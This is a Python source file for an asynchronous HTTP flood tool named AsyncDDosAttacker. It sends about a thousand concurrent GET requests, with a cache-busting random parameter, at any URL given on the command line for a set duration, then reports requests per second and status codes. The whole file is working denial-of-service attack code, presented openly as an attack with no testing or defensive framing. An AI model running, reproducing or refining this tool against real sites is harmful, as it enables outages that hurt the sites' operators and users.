import asyncio
import aiohttp
import time
import logging
import argparse
import os
from typing import List
import json

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

class AsyncDDosAttacker:
    """Async version of DDoS attacker for better performance"""
    
    def __init__(self, target_url: str, concurrency: int = 1000, duration: int = 120):
        self.target_url = target_url
        self.concurrency = concurrency
        self.duration = duration
        self.stats = {
            'requests_sent': 0,
            'responses_received': 0,
            'errors': 0,
            'status_codes': {}
        }
        
    async def make_request(self, session: aiohttp.ClientSession, semaphore: asyncio.Semaphore):
        """Make a single request with proper error handling"""
        async with semaphore:
            try:
                async with session.get(
                    self.target_url,
                    timeout=aiohttp.ClientTimeout(total=5),
                    params={'rand': int(time.time() * 1000000)}
                ) as response:
                    self.stats['requests_sent'] += 1
                    self.stats['responses_received'] += 1
                    
                    status = response.status
                    self.stats['status_codes'][status] = self.stats['status_codes'].get(status, 0) + 1
                    
            except Exception as e:
                self.stats['requests_sent'] += 1
                self.stats['errors'] += 1
                
    async def attack_worker(self):
        """Worker that continuously makes requests"""
        semaphore = asyncio.Semaphore(self.concurrency)
        
        connector = aiohttp.TCPConnector(
            limit=self.concurrency,
            limit_per_host=self.concurrency,
            keepalive_timeout=30,
            enable_cleanup_closed=True
        )
        
        timeout = aiohttp.ClientTimeout(total=10, connect=5)
        
        async with aiohttp.ClientSession(
            connector=connector,
            timeout=timeout,
            headers={
                'User-Agent': 'AsyncDDoSAttacker/1.0',
                'Connection': 'keep-alive'
            }
        ) as session:
            
            end_time = time.time() + self.duration
            tasks = []
            
            while time.time() < end_time:
                if len(tasks) < self.concurrency:
                    task = asyncio.create_task(self.make_request(session, semaphore))
                    tasks.append(task)
                
                # Clean up completed tasks
                tasks = [task for task in tasks if not task.done()]
                
                # Brief pause to prevent overwhelming
                await asyncio.sleep(0.001)
            
            # Wait for remaining tasks
            if tasks:
                await asyncio.gather(*tasks, return_exceptions=True)
    
    async def run_attack(self):
        """Run the async attack"""
        logger.info(f"🚀 Starting async DDoS attack on {self.target_url}")
        logger.info(f"Concurrency: {self.concurrency} | Duration: {self.duration}s")
        
        start_time = time.time()
        await self.attack_worker()
        elapsed = time.time() - start_time
        
        logger.info("📊 Attack Statistics:")
        logger.info(f"  Duration: {elapsed:.2f}s")
        logger.info(f"  Requests sent: {self.stats['requests_sent']}")
        logger.info(f"  Responses received: {self.stats['responses_received']}")
        logger.info(f"  Errors: {self.stats['errors']}")
        logger.info(f"  RPS: {self.stats['requests_sent']/elapsed:.2f}")
        logger.info(f"  Status codes: {json.dumps(self.stats['status_codes'], indent=2)}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='Async DDoS Attacker')
    parser.add_argument('--url', required=True, help='Target URL')
    parser.add_argument('--concurrency', type=int, default=1000, help='Concurrent requests')
    parser.add_argument('--duration', type=int, default=120, help='Attack duration in seconds')
    
    args = parser.parse_args()
    
    attacker = AsyncDDosAttacker(args.url, args.concurrency, args.duration)
    asyncio.run(attacker.run_attack())
